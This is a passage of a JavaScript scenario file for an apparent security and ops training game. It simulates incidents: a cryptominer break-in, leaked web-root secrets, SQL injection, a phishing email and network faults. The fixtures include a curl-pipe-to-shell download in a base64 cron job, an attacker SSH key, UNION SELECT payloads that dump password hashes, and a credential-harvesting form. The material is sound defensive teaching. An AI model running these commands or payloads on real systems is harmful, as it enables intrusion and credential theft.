    'Allow SSH and the web <em>before</em> enabling the firewall: <code>sudo ufw allow 22/tcp</code>, <code>sudo ufw allow 80/tcp</code>. Rules are checked top to bottom, so put the block first: <code>sudo ufw insert 1 deny from 198.51.100.77</code>. Then <code>sudo ufw enable</code>.',
    'Edit <code>/etc/ssh/sshd_config</code>: <code>PasswordAuthentication no</code> and <code>PermitRootLogin no</code>. Then <code>sudo systemctl reload ssh</code> so the running server picks it up.',
  ],
  learned: [
    '<b>Logs answer “who” in one pipeline.</b> <code>grep | awk | sort | uniq -c | sort -rn</code> is the most useful line in incident response.',
    '<b>Firewall rules are ordered.</b> ufw appends new rules, and the first match wins. A deny added after “allow 22” never fires; <code>ufw insert 1</code> puts it first.',
    '<b>Never enable a firewall before allowing your own access.</b> On a remote server, that is a trip to the data centre.',
    '<b>Blocking an IP is a plaster; keys are the cure.</b> With passwords off, brute force cannot succeed from any address. fail2ban automates the blocking for the noise that remains.',
  ],
},
{
  id: 'break-in', track: 'sec', no: 'SEC-0931', sev: 'P1', level: 'Advanced', minutes: 30,
  title: 'Cryptominer on web-03', host: 'web-03', from: 'Hosting provider · abuse notice',
  summary: 'The provider says web-03 is mining crypto. Find how they got in, and evict them for good.',
  ticket: ['Abuse notice from the provider: <b>web-03 is talking to a known cryptomining pool</b> and the CPU has been pinned since last night.', 'Find out how the attacker got in, stop the miner, remove every way they left to come back, and lock the account they used. Work in the right order: some of what they left will reinstall the miner.'],
  setup(m) {
    m.hostname = 'web-03'; m.write('/etc/hostname', 'web-03\n');
    m.users.backup = { uid: 1005, groups: ['backup'], home: '/home/backup', shell: '/bin/bash' };
    m.mkdir('/home/backup', { owner: 'backup', group: 'backup', mode: 0o750 });
    m.mkdir('/home/backup/.ssh', { owner: 'backup', group: 'backup', mode: 0o700 });
    m.write('/home/backup/.ssh/authorized_keys', 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIM3n8Lq0yR4c2Wb7xVfP0eK backup@nas-01\nssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIK9zZt1xQ7vH2dA5pR0wLmN root@vps-7731\n', { owner: 'backup', group: 'backup', mode: 0o600 });
    m.write('/home/backup/.bash_history', 'id\nuname -a\ncat /proc/cpuinfo | grep processor | wc -l\ncd /tmp\nmkdir .cache\ncurl -fsSL http://198.51.100.23/k.sh | sh\n(crontab -l; echo "*/10 * * * * echo Y3Vy…") | crontab -\necho ssh-ed25519 AAAA…root@vps-7731 >> ~/.ssh/authorized_keys\nhistory -c\n', { owner: 'backup', group: 'backup', mode: 0o600 });
    m.write('/usr/local/bin/backup.sh', '#!/bin/sh\nrsync -a /var/www/ nas-01:/backups/web-03/\n', { mode: 0o755 });
    const r = rng(931), rows = [];
    for (let i = 0; i < 340; i++) rows.push({ t: 600 + Math.floor(r() * 2400), line: (mi, s) => sshFail(r, '198.51.100.23', 'backup', mi, s, false).replace('Nov 30 02', 'Nov 29 22').replace('web-01', 'web-03') });
    rows.push({ t: 3061, line: () => 'Nov 29 22:51:01 web-03 sshd[22107]: Accepted password for backup from 198.51.100.23 port 51122 ssh2' });
    rows.push({ t: 3062, line: () => 'Nov 29 22:51:01 web-03 sshd[22107]: pam_unix(sshd:session): session opened for user backup(uid=1005) by (uid=0)' });
    rows.push({ t: 3540, line: () => 'Nov 29 22:59:00 web-03 sshd[22107]: pam_unix(sshd:session): session closed for user backup' });
    rows.push({ t: 3590, line: () => 'Nov 30 02:58:40 web-03 sshd[9921]: Accepted publickey for admin from 10.0.5.99 port 51022 ssh2' });
    m.write('/var/log/auth.log', render(rows), { group: 'adm', mode: 0o640 });
    m.lastLog = ['admin    pts/0        10.0.5.99        Mon Nov 30 02:58   still logged in', 'backup   pts/1        198.51.100.23    Fri Nov 29 22:51 - 22:59  (00:08)', 'admin    pts/0        10.0.5.99        Fri Nov 29 17:02 - 18:40  (01:38)'];
    const payload = 'curl -fsSL http://198.51.100.23/k.sh | sh';
    m.crontabs.backup = `# m h  dom mon dow   command\n0 3 * * * /usr/local/bin/backup.sh\n*/10 * * * * echo ${b64e(payload)} | base64 -d | sh\n`;
    const drop = mm => {
      mm.mkdir('/tmp/.cache', { owner: 'backup', group: 'backup' });
      const f = mm.write('/tmp/.cache/kswapd0', '\x7fELF', { owner: 'backup', group: 'backup', mode: 0o755, size: 2.3 * M }); f.kind = 'ELF 64-bit LSB executable, x86-64, statically linked, stripped';
      mm.write('/tmp/.cache/config.json', '{\n  "pools": [{ "url": "198.51.100.23:3333", "user": "4AdUndXHHZ6cfufTMvppY6JwXNouMBzSkbLYfpAV5Usx3skxNgYeYTRj5UzqtReoS44qo9mtmXCqY45DJ852K5Jv2684Rge" }],\n  "cpu": { "max-threads-hint": 100 }\n}\n', { owner: 'backup', group: 'backup' });
      return mm.spawn({ user: 'backup', cmd: '/tmp/.cache/kswapd0 -c /tmp/.cache/config.json', cpu: 388, mem: 2.4, start: 'Nov29', time: '1102:41', stat: 'Rl', tag: 'miner' });
    };
    drop(m);
    m.spawn({ pid: 61, cmd: '[kswapd0]', kernel: true, cpu: 0.0, mem: 0 });
    m.spawn({ user: 'backup', cmd: 'sh -c /tmp/.cache/kswapd0 -c /tmp/.cache/config.json', cpu: 0, mem: 0.1, start: 'Nov29', stat: 'S', tag: 'miner-sh' });
    addNginx(m, { name: 'site.conf', conf: 'server {\n    listen 80;\n    root /var/www/html;\n}\n' });
    m.load = [4.1, 4.0, 4.0];
    m.onTick = mm => {
      const cron = mm.crontabs.backup || '';
      // Locking the password does not stop cron: the job keeps running until it is removed.
      const persistent = /base64 -d \| sh|k\.sh/.test(cron);
      const running = mm.procs.some(p => p.tag === 'miner');
      if (persistent && !running && mm.minute % 4 === 0) { drop(mm); mm.flags.respawned = (mm.flags.respawned || 0) + 1; mm.syslog.push(`Nov 30 03:${two(14 + mm.minute % 40)}:00 web-03 CRON[${7000 + mm.minute}]: (backup) CMD (echo ${b64e(payload)} | base64 -d | sh)`); }
      mm.load = mm.procs.some(p => p.tag === 'miner') ? [4.1, 4.0, 4.0] : [0.3, 1.2, 2.8];
    };
  },
  questions: [
    { text: 'Which IP address did the attacker log in from?', answers: ['198.51.100.23'] },
    { text: 'Which account did they break into?', answers: ['backup'] },
  ],
  objectives: [
    { text: 'The persistence in cron is gone (the backup job itself stays)', check: m => { const c = m.crontabs.backup || ''; return !/base64|k\.sh|198\.51\.100\.23/.test(c) && c.includes('backup.sh'); } },
    { text: 'The miner is no longer running', check: m => !m.procs.some(p => p.tag === 'miner') },
    { text: 'The miner and its config are deleted from disk', check: m => !m.node('/tmp/.cache/kswapd0') && !m.node('/tmp/.cache/config.json') },
    { text: 'The attacker’s SSH key is removed, the real backup key kept', check: m => { const t = m.read('/home/backup/.ssh/authorized_keys') || ''; return !t.includes('vps-7731') && t.includes('backup@nas-01'); } },
    { text: 'Password logins to the backup account are locked', check: m => !!m.users.backup.locked },
  ],
  hints: [
    '<code>top</code> shows the CPU hog. Real <code>[kswapd0]</code> is a kernel thread with square brackets and no CPU use; a binary in <code>/tmp</code> is not.',
    '<code>sudo grep Accepted /var/log/auth.log</code> and <code>last</code> show who logged in and from where. Hundreds of failures followed by one success is a guessed password.',
    'Persistence first, or it comes back: <code>sudo crontab -u backup -l</code>. Decode the odd line with <code>echo … | base64 -d</code>, then remove that line with <code>sudo crontab -u backup -e</code>.',
    'Then <code>sudo pkill -f kswapd0 -c</code> or <code>sudo kill PID</code>, <code>sudo rm -r /tmp/.cache</code>, edit <code>/home/backup/.ssh/authorized_keys</code> with sudo nano, and <code>sudo passwd -l backup</code>.',
  ],
  learned: [
    '<b>Order matters in eviction.</b> Remove persistence (cron, keys) before killing processes, or the attacker’s own scheduler reinstalls everything.',
    '<b>Attackers hide in plain sight.</b> A process named like a kernel thread, a dot-directory in <code>/tmp</code>, and a base64 blob in cron are all classic.',
    '<b>Look for every door.</b> The cron job brought the miner back; the SSH key would have let them back in even after a password change.',
    '<b>Root cause: a guessable password on an internet-facing account.</b> Real cleanup continues: disable password SSH, rotate credentials the account could read, and, if root was ever reached, rebuild the server from a clean image.',
  ],
},
{
  id: 'leaky-web', track: 'sec', no: 'SEC-0944', sev: 'P1', level: 'Intermediate', minutes: 20,
  title: 'Secrets served from the web root', host: 'shop-02', from: 'Bug bounty report',
  summary: 'A researcher downloaded our .env file over HTTP. Who else did?',
  ticket: ['A bug bounty hunter writes: “<code>https://shop.example.com/.env</code> returns your Stripe secret key. So does <code>/.git/config</code>, and there is a database dump at <code>/backup.sql</code>.”', 'Close the leak, find out who else downloaded the secrets, and make sure nginx is serving the fixed config.'],
  setup(m) {
    m.hostname = 'shop-02'; m.write('/etc/hostname', 'shop-02\n');
    const root = '/var/www/shop';
    m.mkdir(root, { owner: 'www-data', group: 'www-data' });
    m.write(root + '/index.html', '<!doctype html><title>Shop</title><h1>Shop</h1>\n', { owner: 'www-data', group: 'www-data' });
    m.write(root + '/.env', 'APP_ENV=production\nDB_PASSWORD=Sup3rS3cret!\nSTRIPE_SECRET_KEY=sk_live_EXAMPLE_DO_NOT_USE_51Hx9\nMAIL_PASSWORD=smtp-pass-2291\n', { owner: 'www-data', group: 'www-data' });
    m.mkdir(root + '/.git', { owner: 'www-data', group: 'www-data' });
    m.write(root + '/.git/config', '[core]\n\trepositoryformatversion = 0\n[remote "origin"]\n\turl = https://deploy:ghp_EXAMPLEtoken000@github.com/example/shop.git\n', { owner: 'www-data', group: 'www-data' });
    m.write(root + '/backup.sql', '-- PostgreSQL database dump\nCREATE TABLE users (id serial, email text, password_hash text);\n', { owner: 'www-data', group: 'www-data', size: 184 * M });
    const conf = `server {
    listen 80;
    server_name shop.example.com;
    root /var/www/shop;
    index index.html;

    location / {
        try_files $uri $uri/ =404;
    }
}
`;
    addNginx(m, { name: 'shop.conf', conf });
    const r = rng(944), rows = normalTraffic(r, 160);
    const scan = [['/wp-login.php', 404], ['/.env', 200], ['/.git/config', 200], ['/.git/HEAD', 200], ['/backup.sql', 200], ['/phpmyadmin/', 404], ['/.aws/credentials', 404], ['/config.php.bak', 404]];
    scan.forEach(([p, s], i) => rows.push({ t: 1800 + i * 3, line: (mi, se) => accessLine('192.0.2.66', mi, se, `GET ${p} HTTP/1.1`, s, s === 200 ? (p === '/backup.sql' ? 192937411 : 241) : 162, 'Mozilla/5.0 (compatible; scanner/2.1)') }));
    rows.push({ t: 2900, line: (mi, se) => accessLine('203.0.113.200', mi, se, 'GET /.env HTTP/1.1', 200, 241, 'curl/8.5.0') });
    m.mkdir('/var/log/nginx', { group: 'adm' });
    m.write('/var/log/nginx/access.log', render(rows), { group: 'adm', mode: 0o640 });
    m.http = req => {
      if (req.svc !== 'nginx') return { status: 200, body: 'OK\n' };
      const live = m.flags.nginxLive || '';
      const p = decodeURIComponent(req.path.split('?')[0]);
      const blocksDot = /location\s+~\*?\s+\S*\\\.\S*\s*\{[^}]*\b(deny\s+all|return\s+40[34])/.test(live);
      if (blocksDot && /\/\.(?!well-known)/.test(p)) return { status: 403, body: '<h1>403 Forbidden</h1>\n' };
      const rootDir = /root\s+([^;]+);/.exec(live)?.[1] || root;
      const f = p === '/' ? rootDir + '/index.html' : rootDir + p;
      const n = m.node(f);
      if (n?.type === 'f') return { status: 200, headers: { 'content-type': 'text/plain' }, body: n.size > 1 * M ? `[${OpsTerm.human(n.size)} of SQL dump…]\n` : n.content };
      return { status: 404, body: '<h1>404 Not Found</h1>\n' };
    };
  },
  questions: [
    { text: 'Besides the researcher (203.0.113.200), which IP downloaded the secrets?', answers: ['192.0.2.66'] },
    { text: 'Which leaked file holds the payment key?', answers: ['.env', '/.env', '/var/www/shop/.env'] },
  ],
  objectives: [
    { text: 'http://localhost/.env and /.git/config are no longer served', check: m => [ '/.env', '/.git/config' ].every(p => (m.http({ svc: 'nginx', path: p }).status >= 400)) && m.services.nginx.active === 'active' },
    { text: 'backup.sql is out of the web root', check: m => ![...m.fs.keys()].some(k => k.startsWith('/var/www/') && k.endsWith('.sql')) },
    { text: 'nginx config is valid and the fix is live (reloaded)', check: m => !nginxErrors(m) && m.services.nginx.active === 'active' && m.flags.nginxLive === m.read('/etc/nginx/sites-enabled/shop.conf') },
  ],
  hints: [
    'Reproduce it first: <code>curl http://localhost/.env</code>. Then see who else did: <code>sudo grep -E "\\.env|\\.git|backup\\.sql" /var/log/nginx/access.log</code>.',
    'Add a block inside <code>server { … }</code> in <code>/etc/nginx/sites-enabled/shop.conf</code>:<br><code>location ~ /\\. { deny all; }</code>',
    'Test and apply: <code>sudo nginx -t &amp;&amp; sudo systemctl reload nginx</code>. Check with <code>curl -I http://localhost/.env</code>.',
    'A database dump never belongs in a web root: <code>sudo mv /var/www/shop/backup.sql /var/backups/</code> (or delete it).',
  ],
  learned: [
    '<b>The web root is public.</b> Anything inside it is one guessed URL away. Secrets, repositories and dumps live outside it.',
    '<b>Scanners find this in minutes.</b> 192.0.2.66 tried <code>.env</code>, <code>.git</code> and backups in a single burst: automated tools probe every server for exactly these files.',
    '<b>Closing the leak is not the end.</b> Every secret that was served is compromised: rotate the Stripe key, the DB password, the SMTP password and the GitHub token, then check those services for misuse.',
    '<b>Reload or it did not happen.</b> Editing a config changes nothing until nginx reloads it; <code>nginx -t</code> first keeps a typo from taking the site down.',
  ],
},
{
  id: 'sqli-logs', track: 'sec', no: 'SEC-0950', sev: 'P2', level: 'Intermediate', minutes: 15,
  title: 'SQL injection in the access log', host: 'shop-01', from: 'WAF vendor · weekly report',
  summary: 'Someone tried to dump the database through the shop. Reconstruct the attack and block it.',
  ticket: ['The weekly WAF report mentions <b>“SQL injection attempts”</b> against shop-01 last night, with no detail.', 'Use the nginx access log to work out who attacked, which page is vulnerable, what they were after and what tool they used. Then block them at the firewall without breaking the site for everyone else.'],
  setup(m) {
    m.hostname = 'shop-01'; m.write('/etc/hostname', 'shop-01\n');
    const r = rng(950), rows = normalTraffic(r, 260);
    const ua = 'sqlmap/1.8.4#stable (https://sqlmap.org)';
    const atk = [
      ['/products?id=12%27', 500, 1240], ['/products?id=12%20AND%201%3D1', 200, 8800], ['/products?id=12%20AND%201%3D2', 200, 2101],
      ['/products?id=12%27%20OR%20%271%27%3D%271', 200, 88410], ['/products?id=12%20ORDER%20BY%206--', 500, 1240], ['/products?id=12%20ORDER%20BY%205--', 200, 8800],
      ['/products?id=-1%20UNION%20SELECT%201,version(),3,4,5--', 200, 8912], ['/products?id=-1%20UNION%20SELECT%201,table_name,3,4,5%20FROM%20information_schema.tables--', 200, 15022],
      ['/products?id=-1%20UNION%20SELECT%201,column_name,3,4,5%20FROM%20information_schema.columns%20WHERE%20table_name%3D%27users%27--', 200, 9120],
      ['/products?id=-1%20UNION%20SELECT%201,email,password_hash,4,5%20FROM%20users--', 200, 412220],
      ['/search?q=lamp%27', 200, 4100], ['/search?q=lamp%27%20OR%201%3D1--', 200, 4100], ['/cart?item=3%27', 404, 162],
    ];
    atk.forEach(([p, s, b], i) => rows.push({ t: 2400 + i * 11, line: (mi, se) => accessLine('198.51.100.140', mi, se, `GET ${p} HTTP/1.1`, s, b, ua) }));
    m.mkdir('/var/log/nginx', { group: 'adm' });
    m.write('/var/log/nginx/access.log', render(rows), { group: 'adm', mode: 0o640 });
    m.ufw.enabled = true;
    m.ufw.rules = [{ action: 'allow', from: 'Anywhere', to: '22/tcp', toKey: '22/tcp', raw: '22/tcp' }, { action: 'allow', from: 'Anywhere', to: '80/tcp', toKey: '80/tcp', raw: '80/tcp' }, { action: 'allow', from: 'Anywhere', to: '443/tcp', toKey: '443/tcp', raw: '443/tcp' }];
    addNginx(m, { name: 'shop.conf', conf: 'server {\n    listen 80;\n    server_name shop.example.com;\n    location / {\n        proxy_pass http://127.0.0.1:3000;\n    }\n}\n' });
    m.service('shop', { desc: 'Shop app', user: 'www-data', cmd: 'node /srv/shop/server.js', procName: 'node', listen: [{ proto: 'tcp', addr: '127.0.0.1', port: 3000 }] });
  },
  questions: [
    { text: 'Which IP ran the attack?', answers: ['198.51.100.140'] },
    { text: 'Which page (path) is vulnerable?', answers: ['/products', 'products'] },
    { text: 'Which table did they dump?', answers: ['users'] },
    { text: 'Which tool did they use?', answers: ['sqlmap'] },
  ],
  objectives: [
    { text: 'The firewall really blocks 198.51.100.140 on port 80', check: m => m.ufw.enabled && !m.ufwAllows('198.51.100.140', 80) },
    { text: 'Everyone else can still reach the website and you keep SSH', check: m => m.ufwAllows('203.0.113.50', 80) && m.ufwAllows('10.0.5.99', 22) },
  ],
  hints: [
    'Injection needs quotes and SQL words. URL-encoded, a quote is <code>%27</code> and a space is <code>%20</code>: <code>sudo grep -i "union\\|%27" /var/log/nginx/access.log</code>.',
    'The IP is the first field and the user agent is the last quoted string. <code>awk \'{print $1}\'</code> then <code>sort | uniq -c</code>.',
    'Look at the response sizes (the number after the status). The UNION SELECT that returned 400 KB is the one that worked, and it names the table.',
    'ufw already allows 80 to everyone, and the first matching rule wins. Use <code>sudo ufw insert 1 deny from 198.51.100.140</code>, then <code>sudo ufw status numbered</code>.',
  ],
  learned: [
    '<b>Logs tell the story in order.</b> A quote that causes a 500, then <code>AND 1=1</code> vs <code>1=2</code>, then <code>ORDER BY</code>, then <code>UNION SELECT</code>: that is how injection is found and exploited, step by step.',
    '<b>Response size is evidence.</b> A 412 KB reply to a product page means data left the building. Assume those password hashes are now offline being cracked.',
    '<b>Blocking an IP does not fix the bug.</b> The real fix is parameterised queries in <code>/products</code>. Then reset user passwords and tell affected users.',
    '<b>Order of rules, again.</b> A deny appended after “allow 80” would have done nothing.',
  ],
},
{
  id: 'phish', track: 'sec', no: 'SEC-0958', sev: 'P3', level: 'Beginner', minutes: 15,
  title: 'Is this invoice email real?', host: 'mail-01', from: 'Finance · reported email',
  summary: 'Finance forwarded a "Microsoft 365 invoice". Read the raw email and decide.',
  ticket: ['Priya in finance reported an email: “<i>Your Microsoft 365 subscription invoice is overdue</i>”. She has not clicked anything.', 'Read the raw message in <code>~/mail/</code>, answer what the headers and link really say, and block the sender at the mail server so the rest of the company never sees it.'],
  setup(m) {
    m.hostname = 'mail-01'; m.write('/etc/hostname', 'mail-01\n');
    const html = '<html><body><h2>Microsoft 365</h2><form action="https://collect.account-verify.example/p.php" method="post">Email <input name="u"> Password <input name="p" type="password"><button>Sign in to view invoice</button></form></body></html>';
    const att = b64e(html).replace(/(.{76})/g, '$1\n');
    m.write('/home/admin/mail/invoice-overdue.eml', `Return-Path: <billing@rnicrosoft-support.com>
Received: from mail.rnicrosoft-support.com (mail.rnicrosoft-support.com [198.51.100.201])
        by mail-01.example.com (Postfix) with ESMTP id 4Yq2kZ1
        for <priya@example.com>; Sat, 30 Nov 2026 01:47:12 +0000 (UTC)
Authentication-Results: mail-01.example.com;
        spf=fail (sender IP is 198.51.100.201) smtp.mailfrom=rnicrosoft-support.com;
        dkim=none; dmarc=fail action=none header.from=rnicrosoft-support.com
From: "Microsoft 365 Billing" <billing@rnicrosoft-support.com>
Reply-To: payments.desk.2291@freemail.example
To: priya@example.com
Subject: ACTION REQUIRED: Microsoft 365 invoice overdue - service suspension in 24h
Date: Sat, 30 Nov 2026 01:47:09 +0000
MIME-Version: 1.0
Content-Type: multipart/mixed; boundary="b1"

--b1
Content-Type: text/html; charset=utf-8

<p>Dear customer,</p>
<p>Your subscription payment failed. Your mailbox will be <b>suspended in 24 hours</b>.</p>
<p><a href="https://login.microsoftonline.com.account-verify.example/invoice?id=8812">https://portal.office.com/billing</a></p>
<p>Microsoft 365 Billing Team</p>

--b1
Content-Type: text/html; name="Invoice_8812.pdf.html"
Content-Disposition: attachment; filename="Invoice_8812.pdf.html"
Content-Transfer-Encoding: base64

${att}
--b1--
`, { owner: 'admin', group: 'admin' });
    m.write('/home/admin/mail/attachments/Invoice_8812.pdf.html.b64', att + '\n', { owner: 'admin', group: 'admin' });
    m.write('/home/admin/mail/team-lunch.eml', `Return-Path: <sam@example.com>
Received: from laptop-sam.example.com (10.0.6.31) by mail-01.example.com (Postfix)
Authentication-Results: mail-01.example.com; spf=pass smtp.mailfrom=example.com; dkim=pass header.d=example.com; dmarc=pass
From: Sam Okafor <sam@example.com>
To: team@example.com
Subject: Team lunch Friday?
Date: Fri, 29 Nov 2026 15:02:11 +0000

Tacos at 12:30? Reply by Thursday.
`, { owner: 'admin', group: 'admin' });
    m.write('/etc/postfix/main.cf', 'myhostname = mail-01.example.com\nsmtpd_sender_restrictions = check_sender_access hash:/etc/postfix/sender_access, permit\n');
    m.write('/etc/postfix/sender_access', '# domain or address          action\nspam-blaster.example         REJECT\n');
    m.write('/etc/postfix/sender_access.db', '', { size: 12 * K });
    m.flags.postmapped = m.read('/etc/postfix/sender_access');
    m.service('postfix', { desc: 'Postfix Mail Transport Agent', cmd: '/usr/lib/postfix/sbin/master -w', procName: 'master', listen: [{ proto: 'tcp', addr: '0.0.0.0', port: 25 }] });
    m.cmds = {
      postmap: (c, args) => {
        if (c.user !== 'root') return { out: '', err: 'postmap: fatal: open database /etc/postfix/sender_access.db: Permission denied (try sudo)', code: 1 };
        const f = c.m.abs(args.filter(a => !a.startsWith('-'))[0] || '').replace(/^hash:/, '');
        if (!c.m.node(f)) return { out: '', err: `postmap: fatal: open ${f}: No such file or directory`, code: 1 };
        c.m.flags.postmapped = c.m.read(f); return { out: '', err: '', code: 0 };
      },
    };
    m.cmds.postmap.help = 'rebuild a Postfix lookup table: postmap FILE';
  },
  questions: [
    { text: 'Which domain really sent it?', answers: ['rnicrosoft-support.com'] },
    { text: 'Did SPF pass or fail?', answers: ['fail', 'failed'] },
    { text: 'Which domain does the link really point to?', answers: ['account-verify.example'] },
    { text: 'What does the “PDF” attachment really contain?', answers: ['html', 'a login form', 'login form', 'phishing page', 'html login form', 'form'] },
  ],
  objectives: [
    { text: 'The sender domain is rejected by Postfix (table rebuilt with postmap)', check: m => { const t = m.flags.postmapped || ''; return /^\s*rnicrosoft-support\.com\s+(REJECT|DISCARD|5\d\d)/m.test(t); } },
  ],
  hints: [
    '<code>cat ~/mail/invoice-overdue.eml</code>. Read the headers bottom to top: the display name says Microsoft, but look at the domain after the @. Is that an <b>m</b> or <b>r n</b>?',
    '<code>grep -i "spf\\|dkim\\|dmarc" ~/mail/invoice-overdue.eml</code>. Compare with <code>team-lunch.eml</code>, a real one.',
    'The link text and the link target differ. The real domain is the last two labels before the first slash: everything before that is decoration.',
    'Decode the attachment: <code>base64 -d ~/mail/attachments/Invoice_8812.pdf.html.b64</code>. To block: add <code>rnicrosoft-support.com REJECT</code> to <code>/etc/postfix/sender_access</code> with sudo nano, then <code>sudo postmap /etc/postfix/sender_access</code>.',
  ],
  learned: [
    '<b>Display names are free.</b> Anyone can be “Microsoft 365 Billing”. The domain after the @ is what counts, and lookalikes like <code>rnicrosoft</code> are made to be skimmed.',
    '<b>SPF, DKIM and DMARC</b> are the mail server telling you whether the sender is who it claims. Three fails is a strong signal.',
    '<b>Hover before you click.</b> <code>login.microsoftonline.com.account-verify.example</code> belongs to <code>account-verify.example</code>; the start is just a subdomain.',
    '<b>“.pdf.html” is HTML.</b> Double extensions and urgency (“suspended in 24h”) are the two most reliable tells. Priya reporting instead of clicking is exactly the right reflex.',
  ],
},
// ═══════════════════════════════════════ NETWORK
{
  id: 'no-internet', track: 'net', no: 'NET-0311', sev: 'P2', level: 'Beginner', minutes: 15,
  title: 'app-02 cannot reach the internet', host: 'app-02', from: 'Payments team',
  summary: 'After a “network cleanup” the payments API times out. Local traffic still works.',
  ticket: ['Since last night’s network cleanup, app-02 cannot reach <code>api.stripe.com</code>. It can still talk to the database on the LAN.', 'The network team confirms: gateway <b>10.0.5.1</b>, DNS <b>10.0.5.1</b>. Fix it now, and make sure the fix survives a reboot.'],
  setup(m) {
    m.hostname = 'app-02'; m.ip = '10.0.5.31'; m.write('/etc/hostname', 'app-02\n'); m.write('/etc/hosts', '127.0.0.1 localhost\n10.0.5.31 app-02\n');
    m.net.ifaces[0].ip = '10.0.5.31';
    m.net.routes = [{ dst: '10.0.5.0/24', dev: 'eth0', src: '10.0.5.31' }];
    m.write('/etc/resolv.conf', '# managed by netplan\nnameserver 10.0.5.254\n');
    m.write('/etc/netplan/01-netcfg.yaml', `network:
  version: 2
  ethernets:
    eth0:
      addresses: [10.0.5.31/24]
      # routes:
      #   - to: default
      #     via: 10.0.5.1
      nameservers:
        addresses: [10.0.5.254]
`, { mode: 0o600 });
    m.service('payments', { desc: 'Payments worker', user: 'www-data', cmd: 'node /srv/payments/worker.js', procName: 'node', listen: [] });
    m.write('/var/log/payments.log', '03:10:02 ERROR request to https://api.stripe.com/v1/charges failed: getaddrinfo EAI_AGAIN api.stripe.com\n03:11:02 ERROR request to https://api.stripe.com/v1/charges failed: getaddrinfo EAI_AGAIN api.stripe.com\n');
  },
  objectives: [
    { text: 'A default route via 10.0.5.1 is in place', check: m => m.net.routes.some(r => r.dst === 'default' && r.via === '10.0.5.1') },
    { text: 'Names resolve: api.stripe.com looks up', check: m => !!m.resolve('api.stripe.com').ip },
    { text: 'Both fixes are in /etc/netplan so they survive a reboot', check: m => { const t = (m.read('/etc/netplan/01-netcfg.yaml') || '').split('\n').filter(l => !l.trim().startsWith('#')).join('\n'); const ns = /nameservers:[\s\S]*?addresses:\s*\[([^\]]*)\]/.exec(t)?.[1] || ''; return /via:\s*10\.0\.5\.1\b/.test(t) && ns.split(',').map(s => s.trim()).some(s => m.net.dnsOk.includes(s)); } },
  ],
  hints: [
    'Work up the layers: <code>ip a</code> (address?), <code>ip route</code> (way out?), <code>ping 10.0.5.1</code>, <code>ping 1.1.1.1</code>, then <code>nslookup api.stripe.com</code>.',
    'No line starting with <code>default</code> means no way off the local network: <code>sudo ip route add default via 10.0.5.1</code>.',
    '<code>cat /etc/resolv.conf</code>: 10.0.5.254 does not answer. The real DNS server is 10.0.5.1.',
    'Make it permanent in <code>/etc/netplan/01-netcfg.yaml</code> with sudo nano: uncomment the routes block and set the nameserver to 10.0.5.1, then <code>sudo netplan apply</code>.',
  ],
  learned: [
    '<b>Debug bottom-up.</b> Address, then route, then gateway, then an IP on the internet, then a name. The first step that fails is where the problem lives.',
    '<b>LAN works, internet doesn’t</b> almost always means the default route. <b>IPs work, names don’t</b> means DNS.',
    '<b>Runtime vs persistent.</b> <code>ip route add</code> fixes it until reboot; netplan (or your distro’s equivalent) is what the box boots with. Fix both, or the outage returns at 4 a.m. after a kernel update.',
  ],
},
{
  id: 'port-closed', track: 'net', no: 'NET-0318', sev: 'P2', level: 'Intermediate', minutes: 20,
  title: 'API port unreachable from web-01', host: 'api-01', from: 'Web team',
  summary: 'The API answers locally, but web-01 cannot connect to port 3000.',
  ticket: ['After moving the API to the new <b>api-01</b> (10.0.5.40), web-01 (10.0.5.24) cannot reach it on port 3000. On api-01 itself, <code>curl localhost:3000/health</code> works fine.', 'Make it reachable from web-01, but do not expose the API to the whole internet. Test from web-01 with <code>from web-01 curl http://10.0.5.40:3000/health</code>.'],
  setup(m) {
    m.hostname = 'api-01'; m.ip = '10.0.5.40'; m.write('/etc/hostname', 'api-01\n'); m.write('/etc/hosts', '127.0.0.1 localhost\n10.0.5.40 api-01\n10.0.5.24 web-01\n'); m.net.ifaces[0].ip = '10.0.5.40'; m.net.routes[0].src = '10.0.5.40';
    m.mkdir('/srv/api', { owner: 'www-data', group: 'www-data' });
    m.write('/srv/api/.env', 'NODE_ENV=production\nHOST=127.0.0.1\nPORT=3000\n', { owner: 'www-data', group: 'www-data', mode: 0o640 });
    const listen = mm => [{ proto: 'tcp', addr: mm.flags.apiHost, port: mm.flags.apiPort }];
    const readEnv = mm => { const t = mm.read('/srv/api/.env') || ''; mm.flags.apiHost = /HOST=([\d.]+)/.exec(t)?.[1] || '127.0.0.1'; mm.flags.apiPort = +(/PORT=(\d+)/.exec(t)?.[1] || 3000); };
    readEnv(m);
    m.service('api', { desc: 'Orders API', user: 'www-data', cmd: 'node /srv/api/server.js', procName: 'node', cpu: 2.2, mem: 5.1, listen, onStart: readEnv });
    m.log('api', 'api listening on http://127.0.0.1:3000');
    m.ufw.enabled = true;
    m.ufw.rules = [{ action: 'allow', from: 'Anywhere', to: '22/tcp', toKey: '22/tcp', raw: '22/tcp' }];
    m.http = req => ({ status: 200, headers: { 'content-type': 'application/json' }, body: '{"status":"ok","db":"up"}\n' });
    m.cmds = {
      from: (c, args) => {
        const [host, cmd, ...rest] = args;
        if (host !== 'web-01') return { out: '', err: 'from: only web-01 is set up for testing in this case', code: 1 };
        const url = rest.filter(a => !a.startsWith('-')).pop() || '';
        const mm = /(?:https?:\/\/)?([\d.a-z-]+):(\d+)/.exec(url) || (cmd === 'nc' ? [null, rest.filter(a => !a.startsWith('-'))[0], rest.filter(a => !a.startsWith('-'))[1]] : null);
        if (!mm) return { out: '', err: 'usage: from web-01 curl http://10.0.5.40:3000/health', code: 1 };
        const [, h, p] = mm, port = +p;
        if (h !== '10.0.5.40' && h !== 'api-01') return { out: '', err: `from web-01: only api-01 (10.0.5.40) is reachable in this case`, code: 1 };
        const l = c.m.listeners().find(x => x.port === port && (x.addr === '0.0.0.0' || x.addr === '10.0.5.40'));
        if (!c.m.ufwAllows('10.0.5.24', port)) return { out: '', err: `[web-01] curl: (28) Failed to connect to 10.0.5.40 port ${port} after 10001 ms: Timeout was reached`, code: 28 };
        if (!l) return { out: '', err: `[web-01] curl: (7) Failed to connect to 10.0.5.40 port ${port} after 1 ms: Connection refused`, code: 7 };
        return { out: '[web-01] {"status":"ok","db":"up"}\n', err: '', code: 0 };
      },
    };
    m.cmds.from.help = 'run a test from another host: from web-01 curl URL';
  },
  objectives: [
    { text: 'The API listens on the network, not only on localhost', check: m => m.listeners().some(l => l.svc === 'api' && (l.addr === '0.0.0.0' || l.addr === '10.0.5.40')) },
